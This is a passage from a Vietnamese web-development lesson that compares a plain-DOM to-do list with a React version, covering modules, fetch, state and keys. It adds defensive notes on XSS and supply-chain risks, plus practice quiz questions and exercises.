<p>Hai thay đổi đáng nhìn kỹ. Một: <code>ViecItem</code> chỉ có <strong>một</strong> nơi dựng <code>&lt;li&gt;</code> — sửa một lần, mọi danh sách ăn theo. Hai: mô hình tư duy đổi từ "sửa trang cho khớp" sang <strong>"giao diện là hàm của dữ liệu"</strong>: có <code>dsViec</code>, gọi <code>ve()</code>, giao diện ra. Muốn đổi giao diện thì đổi dữ liệu rồi gọi lại <code>ve()</code>. Chú ý <code>doiTrangThai</code> không sửa phần tử cũ mà <strong>tạo mảng mới</strong> bằng <code>map</code> và <code>{ ...v, xong: !v.xong }</code> (sao chép object rồi đổi một thuộc tính) — thói quen này React bắt buộc.</p>
<h4>"Giao diện = hàm của dữ liệu", nhìn bằng một mô hình đồ chơi</h4>
<p>Để ý tưởng này lộ rõ, mình bỏ DOM đi, chỉ cho hàm trả về chữ HTML, rồi so hai trạng thái theo <strong>định danh (id)</strong> của từng dòng để biết dòng nào phải đụng vào. Đây là <strong>mô hình đồ chơi</strong> để thấy ý tưởng; React thật làm việc tinh vi hơn nhiều (xem <a href="/courses/react/learn?lessonSlug=rx-11-1-virtual-dom">react bài 11.1</a>).</p>
<pre><code class="language-javascript">function renderViec(v) {
  return &#96;&lt;li&gt;&#36;{v.xong ? "✅" : "⬜"} &#36;{v.tieuDe}&lt;/li&gt;&#96;;
}
function renderDanhSach(ds) {
  return &#96;&lt;ul&gt;&#92;n&#36;{ds.map((v) =&gt; "  " + renderViec(v)).join("&#92;n")}&#92;n&lt;/ul&gt;&#96;;
}</code></pre>
<pre><code class="language-javascript"><span class="tok-comment">// So sánh theo key (id) để biết phải sửa gì: ý tưởng của "reconciliation"</span>
function soSanh(cu, moi) {
  const viecCu = new Map(cu.map((v) =&gt; [v.id, v]));
  const viecMoi = new Map(moi.map((v) =&gt; [v.id, v]));
  const buoc = [];
  for (const [id, v] of viecMoi) {
    if (!viecCu.has(id)) buoc.push(&#96;THÊM  dòng id=&#36;{id}&#96;);
    else if (renderViec(viecCu.get(id)) !== renderViec(v)) buoc.push(&#96;SỬA   dòng id=&#36;{id}&#96;);
  }
  for (const id of viecCu.keys()) if (!viecMoi.has(id)) buoc.push(&#96;XOÁ   dòng id=&#36;{id}&#96;);
  return buoc;
}
console.log("--- chỉ phải đụng vào những dòng này ---");
console.log(soSanh(truoc, sau).join("&#92;n"));</code></pre>
<div class="out">--- giao diện từ state TRƯỚC ---
&lt;ul&gt;
  &lt;li&gt;✅ Vẽ wireframe&lt;/li&gt;
  &lt;li&gt;⬜ Viết CSS&lt;/li&gt;
  &lt;li&gt;⬜ Kiểm form&lt;/li&gt;
&lt;/ul&gt;
--- giao diện từ state SAU ---
&lt;ul&gt;
  &lt;li&gt;✅ Vẽ wireframe&lt;/li&gt;
  &lt;li&gt;✅ Viết CSS&lt;/li&gt;
  &lt;li&gt;⬜ Đưa lên GitHub Pages&lt;/li&gt;
&lt;/ul&gt;
--- chỉ phải đụng vào những dòng này ---
SỬA   dòng id=2
THÊM  dòng id=4
XOÁ   dòng id=3</div>
<p>Cùng dữ liệu → cùng giao diện (hàm "thuần": không phụ thuộc gì ngoài đầu vào). Và nhờ mỗi dòng có <code>id</code>, ta biết dòng 2 <strong>đổi</strong>, dòng 4 <strong>thêm</strong>, dòng 3 <strong>xoá</strong>, thay vì dựng lại từ đầu. Chữ <code>id</code> ở đây đóng vai chữ <code>key</code> trong React.</p>
<h4>Bước 2 — vẽ lại cả danh sách và cái giá phải trả</h4>
<p>Trong <code>04-thanh-phan.js</code>, <code>ve()</code> gọi <code>replaceChildren</code>: <strong>vứt cả cây cũ, dựng cây mới</strong>. Đơn giản, nhưng thử xem: gõ "nhớ gửi file" vào ô ghi chú của dòng 1, rồi tick ô vuông ở dòng 3. Chrome thật cho kết quả:</p>
<div class="out">=== 04-thanh-phan.html (vẽ lại cả danh sách) ===
DOM&gt; #dem lúc đầu = Xong 2/5
DOM&gt; ô ghi chú dòng 1 sau khi gõ = "nhớ gửi file"
DOM&gt; #dem sau khi tick dòng 3 = Xong 3/5
DOM&gt; ô ghi chú dòng 1 sau khi tick = ""  &lt;- chữ đã mất</div>
<p>Số "Xong 2/5 → 3/5" đúng, nhưng <strong>chữ bạn vừa gõ ở dòng khác đã biến mất</strong>, vì ô ghi chú cũ bị vứt đi và ô mới trống được dựng lên. (Tương tự: con trỏ nhảy mất, đang cuộn danh sách bị kéo về đầu, hiệu ứng đang chạy bị cắt.) Bạn có hai lối thoát bằng DOM thuần: <strong>(a)</strong> chỉ sửa đúng phần tử đổi (tự theo dõi dòng nào ứng với phần tử nào — nhiều mã hơn, dễ lệch), hoặc <strong>(b)</strong> để một thư viện làm việc đó. Lối (b) chính là cái React cung cấp: bạn mô tả giao diện từ dữ liệu như ở trên, React <strong>so sánh cây mới với cây cũ rồi chỉ sửa chỗ khác</strong>, nên phần tử nào không đổi (cùng loại, cùng <code>key</code>) thì giữ nguyên, kể cả chữ người dùng đang gõ dở trong ô không do React quản lý giá trị.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — sửa dữ liệu tại chỗ rồi tưởng giao diện tự đổi.</strong> Viết <code>v.xong = !v.xong</code> trên mảng cũ rồi truyền <strong>cùng mảng ấy</strong> cho React thì React thấy "vẫn là mảng đó" và <strong>không vẽ lại</strong>. Luôn tạo bản mới (<code>map</code>, <code>filter</code>, <code>{ ...v }</code>, <code>[...ds, moi]</code>) như <code>doiTrangThai</code> ở trên. Nên tập từ bây giờ.</p></div>

<h3>4. Cùng một danh sách: DOM thuần và React, đọc song song</h3>
<p>Đây là danh sách việc <strong>y hệt</strong> trang 04, viết bằng React. Lưu ý trước: <strong>bài này không chạy React</strong>. Lý do thật: JSX (cú pháp giống HTML nằm trong JavaScript) trình duyệt không hiểu, cần công cụ build (như Vite) biên dịch, và cần cài hai gói <code>react</code>, <code>react-dom</code> từ npm. Việc dựng dự án đó là bài đầu của FER202 (và khoá <a href="/courses/react/learn?lessonSlug=rx-0-1-cai-dat">react bài 0.1</a>). Bây giờ bạn chỉ cần <strong>đọc hiểu</strong>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// 05-ViecList.jsx — CÙNG danh sách việc, viết bằng React (chỉ để ĐỌC SO SÁNH, chưa chạy ở bài này)</span>
import { useEffect, useState } from "react";

<span class="tok-comment">// Một "thành phần" = một hàm trả về JSX</span>
function ViecItem({ viec, khiDoi }) {
  return (
    &lt;li className={viec.xong ? "xong" : ""}&gt;
      &lt;input type="checkbox" checked={viec.xong} onChange={() =&gt; khiDoi(viec.id)} /&gt;
      &lt;span className="tieu-de"&gt; {viec.tieuDe} — {viec.nguoiLam}&lt;/span&gt;
      &lt;input className="ghi-chu" placeholder="ghi chú…" /&gt;
    &lt;/li&gt;
  );
}

export default function ViecList() {
  const [dsViec, setDsViec] = useState([]);          <span class="tok-comment">// state: dữ liệu thay đổi theo thời gian</span>
  const [trangThai, setTrangThai] = useState("dang-tai");

  useEffect(() =&gt; {                                   <span class="tok-comment">// chạy sau khi vẽ lần đầu</span>
    fetch("/02-viec.json")
      .then((res) =&gt; {
        if (!res.ok) throw new Error("HTTP " + res.status);
        return res.json();
      })
      .then((du) =&gt; { setDsViec(du); setTrangThai("xong"); })
      .catch(() =&gt; setTrangThai("loi"));
  }, []);

  function doiTrangThai(id) {
    setDsViec(dsViec.map((v) =&gt; (v.id === id ? { ...v, xong: !v.xong } : v)));
  }

  if (trangThai === "dang-tai") return &lt;p&gt;Đang tải…&lt;/p&gt;;
  if (trangThai === "loi") return &lt;p&gt;Không tải được.&lt;/p&gt;;
  if (dsViec.length === 0) return &lt;p&gt;Chưa có việc nào.&lt;/p&gt;; <span class="tok-comment">// rỗng</span>

  return (
    &lt;&gt;
      &lt;p&gt;Xong {dsViec.filter((v) =&gt; v.xong).length}/{dsViec.length}&lt;/p&gt;
      &lt;ul&gt;
        {dsViec.map((v) =&gt; (
          <span class="tok-comment">// key: danh tính ổn định của dòng</span>
          &lt;ViecItem key={v.id} viec={v} khiDoi={doiTrangThai} /&gt;
        ))}
      &lt;/ul&gt;
    &lt;/&gt;
  );
}</code></pre>
<p>Điểm vào của ứng dụng (một dòng gắn thành phần gốc vào thẻ <code>#goc</code> của trang):</p>
<pre><code class="language-javascript"><span class="tok-comment">// 05-main.jsx — điểm vào: gắn thành phần gốc vào #goc</span>
import { createRoot } from "react-dom/client";
import ViecList from "./05-ViecList.jsx";

createRoot(document.getElementById("goc")).render(&lt;ViecList /&gt;);</code></pre>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Hàm = thành phần</div><div class="lz-nsub"><code>function ViecItem({ viec, khiDoi })</code> nhận dữ liệu (gọi là <strong>props</strong>) và trả về giao diện bằng JSX. Giống hệt <code>ViecItem(viec, khiDoi)</code> ở bản DOM. <strong>Tên phải viết hoa chữ đầu</strong>, nếu không JSX hiểu là thẻ HTML.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">JSX thay <code>createElement</code></div><div class="lz-nsub">Bạn viết giao diện "như HTML" thay vì bốn năm dòng <code>createElement/append</code>. Chữ trong <code>{…}</code> là biểu thức JavaScript và được React <strong>tự thoát ký tự</strong> (an toàn như <code>textContent</code>). <code>class</code> viết thành <code>className</code>.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle"><code>useState</code> thay biến <code>let dsViec</code></div><div class="lz-nsub"><code>const [dsViec, setDsViec] = useState([])</code>: giá trị hiện tại + hàm để đổi. Gọi <code>setDsViec(mảng mới)</code> thì React <strong>tự gọi lại hàm thành phần</strong> để dựng giao diện mới — việc <code>ve()</code> của bạn.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle"><code>useEffect</code> + <code>fetch</code></div><div class="lz-nsub">Việc phụ (gọi mạng) làm trong <code>useEffect</code>, <strong>sau khi</strong> giao diện đã hiện lần đầu; dãy rỗng <code>[]</code> nghĩa "chỉ làm một lần". Trong bản DOM đó là <code>await fetch</code> ở cấp cao nhất của module. Cái <code>.then/.catch</code> chính là fetch bạn đã học ở mục 2.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle"><code>map</code> + <code>key</code> thay vòng <code>for</code></div><div class="lz-nsub"><code>dsViec.map(v =&gt; &lt;ViecItem key={v.id} … /&gt;)</code>. <code>key</code> là danh tính ổn định của dòng, đúng vai chữ <code>id</code> trong mô hình đồ chơi: nhờ nó React biết dòng nào là dòng nào khi mảng đổi.</div></div></div>
<div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">Bốn trạng thái vẫn còn nguyên</div><div class="lz-nsub">Ba dòng <code>if … return …</code> đầu phần xử lý hiển thị chính là "đang tải", "lỗi" và "rỗng" (<code>dsViec.length === 0</code>) của mục 2; nhánh còn lại là "có dữ liệu". Không có gì mới về ý, chỉ khác cách viết.</div></div></div>
</div>
<table>
<thead><tr><th>Việc cần làm</th><th>DOM thuần (trang 04)</th><th>React (<code>05-ViecList.jsx</code>)</th></tr></thead>
<tbody>
<tr><td>Một dòng giao diện</td><td>Hàm trả về phần tử, tự <code>createElement</code></td><td>Hàm trả về JSX</td></tr>
<tr><td>Dữ liệu thay đổi</td><td><code>let dsViec</code> + tự gọi <code>ve()</code></td><td><code>useState</code>; gọi <code>setDsViec</code> là React tự vẽ lại</td></tr>
<tr><td>Cập nhật giao diện</td><td>Vứt cây cũ, dựng cây mới (<code>replaceChildren</code>)</td><td>So cây mới với cây cũ, chỉ sửa chỗ khác</td></tr>
<tr><td>Bắt sự kiện</td><td><code>addEventListener("change", …)</code></td><td><code>onChange={…}</code> ngay trong JSX</td></tr>
<tr><td>Lấy dữ liệu</td><td><code>await fetch(…)</code> ở cấp cao nhất</td><td><code>fetch</code> trong <code>useEffect</code></td></tr>
<tr><td>Chống XSS khi hiện chữ</td><td>Phải nhớ dùng <code>textContent</code></td><td>Mặc định thoát ký tự trong <code>{…}</code></td></tr>
<tr><td>Chia tệp</td><td>ES module (<code>import</code>/<code>export</code>)</td><td>Cũng ES module, y nguyên</td></tr>
<tr><td>Chạy ở trình duyệt</td><td>Mở thẳng được</td><td>Cần công cụ build biên dịch JSX</td></tr>
</tbody>
</table>
<p>Hãy nhìn các dòng cuối và dòng đầu của bảng: <strong>module, fetch, JSON, <code>map</code>, <code>filter</code>, sự kiện đều giữ nguyên.</strong> Phần mới thật sự của React là: thành phần là luật chính thức, <code>state</code> kích hoạt vẽ lại, và việc so sánh để sửa ít nhất. Học bài này xong, bạn đã sở hữu phần lớn phần nền; FER202 dạy phần còn lại. Cách React khuyên nghĩ về một giao diện (vẽ khung, tách thành phần, xác định đâu là state) có ở <a href="/courses/react/learn?lessonSlug=rx-1-4-chia-nho">react bài 1.4</a> và <a href="/courses/react/learn?lessonSlug=rx-1-3-danh-sach">bài 1.3 về danh sách và key</a>.</p>

<h3>5. Lộ trình tiếp: FER202 và khoá react</h3>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Xong WED201c (TE + PE)</div><div class="lz-nsub">Chắc HTML, CSS, DOM, sự kiện, form. Phần chắc chắn thi nằm ở đây, không phải ở bài này.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Củng cố JavaScript bất đồng bộ + module</div><div class="lz-nsub">Khoá <a href="/courses/web-foundations">web-foundations</a>, chương 5 (event loop, Promise, async/await, fetch, ES module).</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">FER202 — Front-End Web Development with React</div><div class="lz-nsub">Môn kế tiếp trên Academy: <a href="/academy/courses/front-end-web-development-with-react">mở môn FER202</a>.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Khoá react (đi sâu từ số 0)</div><div class="lz-nsub">Bắt đầu: <a href="/courses/react/learn?lessonSlug=rx-1-1-component">bài 1.1 component</a>, <a href="/courses/react/learn?lessonSlug=rx-1-3-danh-sach">1.3 danh sách và key</a>; lấy dữ liệu: <a href="/courses/react/learn?lessonSlug=rx-6-1-fetch">bài 6.1 fetch trong effect</a>; sâu hơn nữa: <a href="/courses/react/learn?lessonSlug=rx-11-2-key-identity">bài 11.2 key và danh tính</a>. Toàn khoá: <a href="/courses/react">React</a>.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Next.js, rồi OJT</div><div class="lz-nsub">Framework dựng trên React mà web này dùng: <a href="/courses/nextjs">Next.js</a>.</div></div></div>
</div>
<p><strong>Bảng "tự kiểm" trước khi sang FER202</strong> — mỗi dòng bạn nên làm được không cần nhìn tài liệu:</p>
<table>
<thead><tr><th>Bạn cần làm được</th><th>Học/ôn ở đâu</th></tr></thead>
<tbody>
<tr><td>Dựng danh sách từ mảng object bằng <code>map</code>/vòng lặp</td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-6-ham-mang-vong-lap">bài 3.6</a>, <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-7-dom-api">3.7</a></td></tr>
<tr><td>Viết và dùng arrow function, destructuring <code>{ viec, khiDoi }</code></td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-6-ham-mang-vong-lap">bài 3.6</a></td></tr>
<tr><td>Bắt sự kiện bằng <code>addEventListener</code></td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-8-su-kien">bài 3.8</a></td></tr>
<tr><td>Tách mã bằng <code>import</code>/<code>export</code>, đọc lỗi module</td><td>mục 1 bài này</td></tr>
<tr><td>Dùng <code>fetch</code>, kiểm <code>res.ok</code>, xử lý bốn trạng thái</td><td>mục 2 bài này</td></tr>
<tr><td>Tạo bản sao thay vì sửa tại chỗ (<code>map</code>, <code>...</code>)</td><td>mục 3 bài này</td></tr>
</tbody>
</table>

<h3>Nâng cao: dynamic import, import map, công cụ build, và rủi ro khi nhúng mã từ ngoài</h3>
<p>Ba mảnh kiến thức "vượt giáo trình" mà người đi làm sớm gặp.</p>
<p><strong>Nhập theo yêu cầu (dynamic import).</strong> <code>import()</code> viết như một lời gọi hàm, trả về Promise, nên bạn chỉ tải một module khi thật cần (ví dụ khi người dùng bấm mở bảng biểu đồ nặng). Minh hoạ (không chạy ở bài này):</p>
<pre><code class="language-javascript"><span class="tok-comment">// 13-minh-hoa.mjs — nhập theo yêu cầu (minh hoạ, KHÔNG chạy ở bài này)</span>
const nut = document.getElementById("nut-bieu-do");

nut.addEventListener("click", async () =&gt; {
  <span class="tok-comment">// chỉ tải bieu-do.js khi người dùng bấm</span>
  const { veBieuDo } = await import("./bieu-do.js");
  veBieuDo(document.getElementById("khung"));
});</code></pre>
<p><strong>Vì sao <code>import { useState } from "react"</code> chạy được trong dự án React mà <code>import … from "01-dinh-dang.js"</code> lại lỗi ở mục 1?</strong> Vì ở dự án React có <strong>công cụ build</strong> (như Vite) đứng giữa: nó thấy tên trần <code>"react"</code>, tìm trong thư mục <code>node_modules</code> do npm cài, rồi gom mọi thứ thành tệp trình duyệt hiểu. Trình duyệt trần thì không biết "react" ở đâu. Ngoài ra trình duyệt có tính năng <strong>import map</strong> (khai báo trong một thẻ <code>&lt;script type="importmap"&gt;</code> để ánh xạ tên trần sang địa chỉ) — dùng cho trang nhỏ không muốn build; chi tiết ở MDN (link cuối bài).</p>
<p><strong>Góc kẻ xấu và sự cố thật khi dùng mã người khác.</strong> Tháng 3/2016, một gói cực nhỏ tên <strong>left-pad</strong> (chỉ làm một việc: thêm ký tự vào đầu chuỗi) bị tác giả gỡ khỏi npm; nhiều dự án phụ thuộc gián tiếp vào nó nên trong một thời gian ngắn không build được cho tới khi npm khôi phục gói. Bài học: một dòng <code>import</code> là <strong>một mối phụ thuộc</strong>; càng nhiều gói càng nhiều thứ ngoài tầm kiểm soát. Nặng hơn: năm 2024, các nhà nghiên cứu bảo mật (như hãng Sansec) cảnh báo rằng tên miền <strong>polyfill.io</strong> — một dịch vụ CDN mà rất nhiều trang nhúng bằng một thẻ script — sau khi đổi chủ đã trả về mã độc cho các trang đó. Phòng: (1) <strong>ghim phiên bản</strong> thư viện và cài về chính dự án thay vì nhúng thẻ <code>script</code> từ địa chỉ lạ; (2) khi buộc dùng CDN, dùng thuộc tính <code>integrity</code> (SRI) nếu nguồn hỗ trợ; (3) xem lại danh sách gói định kỳ.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — nhúng thư viện bằng thẻ script từ một địa chỉ "không ghim" rồi quên.</strong> Địa chỉ kiểu <code>…/latest/…</code> nghĩa là hôm nay bạn chạy bản này, tuần sau có thể chạy bản khác (hoặc của người khác). Hãy ghim đúng số phiên bản, và với dự án nghiêm túc thì cài về bằng npm để khoá phiên bản trong <code>package-lock.json</code>.</p></div>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li><strong>Mỗi tệp một trách nhiệm.</strong> Thường có một module riêng cho việc gọi API (ví dụ <code>api.js</code> chứa hàm lấy JSON như <code>taiViec</code> của mục 2), một module cho định dạng (ngày, tiền), và giao diện nằm chỗ khác. Đổi địa chỉ API ở <strong>một</strong> chỗ.</li>
<li><strong>Địa chỉ API không viết cứng trong mã</strong> mà đọc từ cấu hình môi trường (dev/staging/prod), vì mỗi môi trường một địa chỉ.</li>
<li><strong>Code review sẽ soi:</strong> có kiểm <code>res.ok</code> không; có hiện trạng thái đang tải / lỗi / rỗng không; có <code>innerHTML</code> với dữ liệu ngoài không (thường bị chặn ngay ở review).</li>
<li><strong>Không ai tự dựng lại React bằng tay.</strong> Mô hình ở mục 3 là để bạn <em>hiểu</em>; ở dự án thật bạn dùng React (hoặc Vue, Angular… cùng ý tưởng thành phần + trạng thái). Đồ án SWP391 nếu chọn front-end React sẽ đi đúng con đường này.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ul>
<li><strong>"<code>fetch</code> có ném lỗi khi server trả 404 không?"</strong> — Không. Promise chỉ bị từ chối khi không nhận được phản hồi (mạng lỗi, bị chặn). 404/500 vẫn là phản hồi: phải kiểm <code>res.ok</code> hoặc <code>res.status</code>. Và <code>res.json()</code> là một Promise riêng có thể bị từ chối khi JSON hỏng.</li>
<li><strong>"Module khác script thường chỗ nào?"</strong> — Phạm vi riêng, strict mode mặc định, chạy trễ như <code>defer</code>, chỉ nạp một lần cho mỗi địa chỉ, có <code>import</code>/<code>export</code> và <code>await</code> cấp cao nhất, cần phục vụ qua http(s).</li>
<li><strong>"Vì sao người ta dùng React thay vì DOM thuần?"</strong> — Khi giao diện lớn, DOM thuần buộc bạn tự đồng bộ dữ liệu với giao diện: lặp mã, dễ lệch, vẽ lại cả cây thì mất trạng thái. React cho bạn mô tả giao diện như hàm của dữ liệu (thành phần + state) và tự cập nhật phần thay đổi. Cái giá: cần công cụ build và phải học thêm luật (props, state, key).</li>
</ul>

<h3>🎯 Đề thi hay hỏi</h3>
<p>Nói thẳng: <strong>module, fetch và React không có trong đề cương FLM của WED201c</strong> nên TE/PE khó hỏi sát chúng. Nhưng các câu dưới đây kiểm đúng những ý nền (cú pháp, JSON, an toàn khi chèn chữ) mà đề TE kiểu "cú pháp, thẻ, sự kiện" hay chạm tới. Đây là câu tự soạn theo dạng, không phải đề thật.</p>
<ol>
<li><strong>Tệp <code>util.js</code> có <code>export const a = 1;</code> và <code>export default function f() {}</code>. Dòng nhập nào đúng?</strong> A. <code>import { f, a } from "./util.js"</code> · B. <code>import f, { a } from "./util.js"</code> · C. <code>import a, { f } from "./util.js"</code> · D. <code>import f from { a } "./util.js"</code>. <em>Đáp án B.</em> Export mặc định nhập không ngoặc nhọn (tên tuỳ ý), export có tên nhập trong ngoặc nhọn đúng tên. A sai vì <code>f</code> là mặc định, C đảo vai, D sai cú pháp.</li>
<li><strong>Tệp <code>main.js</code> có <code>import { x } from "./x.js"</code>, được nạp bằng <code>&lt;script src="main.js"&gt;</code>. Console báo "Cannot use import statement outside a module". Sửa thế nào?</strong> A. Đổi đuôi <code>.js</code> thành <code>.html</code> · B. Thêm <code>defer</code> · C. Đổi thành <code>&lt;script type="module" src="main.js"&gt;</code> · D. Xoá dòng import. <em>Đáp án C.</em> <code>defer</code> chỉ hoãn thời điểm chạy, không biến script thường thành module (B sai, hay chọn nhầm).</li>
<li><strong>Đoạn <code>const res = await fetch("/api/ds"); const ds = await res.json(); ve(ds);</code> chạy khi server trả 404 kèm thân <code>{"message":"not found"}</code>. Điều gì xảy ra?</strong> A. <code>fetch</code> bị từ chối, nhảy vào <code>catch</code> · B. <code>res.json()</code> vẫn trả object <code>{message}</code>, không ai báo lỗi, và <code>ve(ds)</code> chạy <code>for…of</code> trên object nên ném <code>TypeError: dsViec is not iterable</code> (một lỗi khó hiểu ở dòng khác, không phải "HTTP 404") · C. Trình duyệt tự thử lại · D. <code>res.ok</code> bằng <code>true</code>. <em>Đáp án B.</em> 404 vẫn là phản hồi hợp lệ (A sai), <code>res.ok</code> là <code>false</code> (D sai); thiếu kiểm <code>res.ok</code> nên dữ liệu của trang lỗi lọt vào <code>ve</code>. Nếu thân 404 là một mảng thì còn tệ hơn: trang vẽ rác mà không báo lỗi nào.</li>
<li><strong>Chuỗi nào là JSON hợp lệ?</strong> A. <code>{ten: "An"}</code> · B. <code>{'ten': 'An'}</code> · C. <code>{"ten": "An",}</code> · D. <code>{"ten": "An"}</code>. <em>Đáp án D.</em> JSON bắt khoá và chuỗi trong ngoặc kép, cấm dấu phẩy thừa (C), cấm ngoặc đơn (B).</li>
<li><strong>Muốn hiện bình luận do người dùng gõ vào <code>&lt;p id="bl"&gt;</code> mà không cho họ chèn mã, dùng dòng nào?</strong> A. <code>bl.innerHTML = nd</code> · B. <code>bl.textContent = nd</code> · C. <code>bl.outerHTML = nd</code> · D. <code>document.write(nd)</code>. <em>Đáp án B.</em> Ba cái còn lại đều phân tích chuỗi thành HTML.</li>
</ol>
<p><strong>Dạng PE nên chuẩn bị</strong> (dạng thường gặp, chưa kiểm được đề cụ thể): cho một mảng object trong JS, dựng danh sách ra trang, thêm nút lọc hoặc đánh dấu hoàn thành. Bạn dùng đúng kỹ năng của mục 3: một hàm dựng một dòng + một hàm vẽ cả danh sách, <code>textContent</code> thay <code>innerHTML</code>. Trong PE cứ viết một tệp JS thường (không cần module hay fetch) trừ khi đề yêu cầu.</p>
<div class="callout warn">Bẫy hay mất điểm: viết <code>import</code> trong tệp PE rồi mở bằng bấm đúp (file://). Trang trắng, bạn tưởng sai logic. Trong phòng thi, nếu không bắt buộc, dùng script thường.</div>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Tạo thư mục <code>a5-demo</code> với <code>02-viec.json</code>, <code>02-fetch.html</code>, <code>02-main.js</code> (gõ lại từ bài). Mở qua Live Server (hoặc <code>node serve.mjs</code> nếu đã có Node).</li>
<li>Thêm việc thứ 6 vào JSON (đúng cú pháp), tải lại: dòng "Đã tải … việc." phải đổi số.</li>
<li>Tách hàm <code>taiViec</code> trong <code>02-main.js</code> thành tệp riêng <code>api.js</code> (<code>export async function taiViec</code>), rồi <code>import { taiViec } from "./api.js"</code> trong <code>02-main.js</code>. Mở DevTools → Network: thấy thêm tệp <code>api.js</code>.</li>
<li>Thử ba lỗi: gõ sai đường dẫn nhập (bỏ <code>./</code>), đổi tên khoá JSON thành không có ngoặc kép, gọi <code>?ds=khong-co.json</code>. Với mỗi lỗi, ghi lại thông báo trong console và nói được cách sửa.</li>
<li>Thử thách: chép <code>04-thanh-phan.js</code> và <code>04-thanh-phan.html</code>, gõ chữ vào ô ghi chú rồi tick một dòng khác — xác nhận chữ biến mất.</li>
</ol>
<p><strong>Đạt khi:</strong> trang hiện "Đã tải 6 việc." với sáu dòng; <code>?ds=khong-co.json</code> hiện "Không tải được: HTTP 404"; tệp <code>api.js</code> hiện trong tab Network; và bạn đọc to được ba thông báo lỗi module ở trên kèm cách sửa.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">module (mô-đun, đơn vị mã một tệp)</span><span class="v">Tệp JavaScript có phạm vi riêng, trao đổi với tệp khác bằng import/export.</span></div>
<div class="kv"><span class="k">import / export (nhập / xuất)</span><span class="v">Từ khoá lấy về / đưa ra một giá trị giữa các module.</span></div>
<div class="kv"><span class="k">fetch (lấy, gọi lấy dữ liệu)</span><span class="v">Hàm gửi yêu cầu mạng, trả Promise của Response.</span></div>
<div class="kv"><span class="k">JSON (ký hiệu đối tượng JavaScript)</span><span class="v">Định dạng chữ để trao đổi dữ liệu; khoá và chuỗi luôn trong ngoặc kép.</span></div>
<div class="kv"><span class="k">component (thành phần)</span><span class="v">Một mẩu giao diện dùng lại được: dữ liệu vào, giao diện ra.</span></div>
<div class="kv"><span class="k">state (trạng thái)</span><span class="v">Dữ liệu thay đổi theo thời gian, quyết định giao diện đang hiện gì.</span></div>
<div class="kv"><span class="k">props (thuộc tính truyền vào)</span><span class="v">Dữ liệu cha đưa cho thành phần con trong React; chỉ đọc.</span></div>
<div class="kv"><span class="k">XSS (chèn mã vào trang)</span><span class="v">Tấn công làm trang chạy mã của kẻ xấu; phòng bằng textContent / thoát ký tự.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Module chia mã thành tệp có phạm vi riêng; nhớ <code>type="module"</code>, <code>./</code>, đuôi <code>.js</code>, và mở qua http chứ không phải file://.</li>
<li>Export có tên nhập bằng ngoặc nhọn, export mặc định nhập không ngoặc; import là liên kết sống và chỉ chạy một lần.</li>
<li><code>fetch</code> chỉ bị từ chối khi mạng lỗi; 404/500 vẫn thành công nên luôn kiểm <code>res.ok</code>, và <code>res.json()</code> có thể lỗi riêng.</li>
<li>Mọi danh sách lấy dữ liệu cần bốn trạng thái: đang tải, lỗi, rỗng, có dữ liệu.</li>
<li>Chữ từ ngoài vào trang dùng <code>textContent</code>, không dùng <code>innerHTML</code>; React làm sẵn việc này trong <code>{…}</code>.</li>
<li>Lặp mã DOM dẫn đến thành phần (hàm: dữ liệu vào, giao diện ra); React thêm state và việc chỉ sửa chỗ thay đổi; kế tiếp là FER202 và khoá react.</li>
</ul>
<p>📌 Nguồn đọc thêm:</p>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/JavaScript/Guide/Modules" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">MDN — JavaScript modules</span><span class="lc-sub">Hướng dẫn đầy đủ về import/export, type="module", dynamic import và import map, kèm bảng trình duyệt hỗ trợ.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/Fetch_API/Using_Fetch" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">MDN — Using the Fetch API</span><span class="lc-sub">Cách dùng fetch, kiểm res.ok, đọc JSON và xử lý lỗi, giải thích bằng ví dụ.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/JSON" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">MDN — JSON</span><span class="lc-sub">JSON.parse, JSON.stringify và các luật cú pháp JSON.</span></span>
</a>
<a class="link-card" href="https://react.dev/learn/thinking-in-react" target="_blank" rel="noopener">
  <span class="lc-ico">⚛️</span>
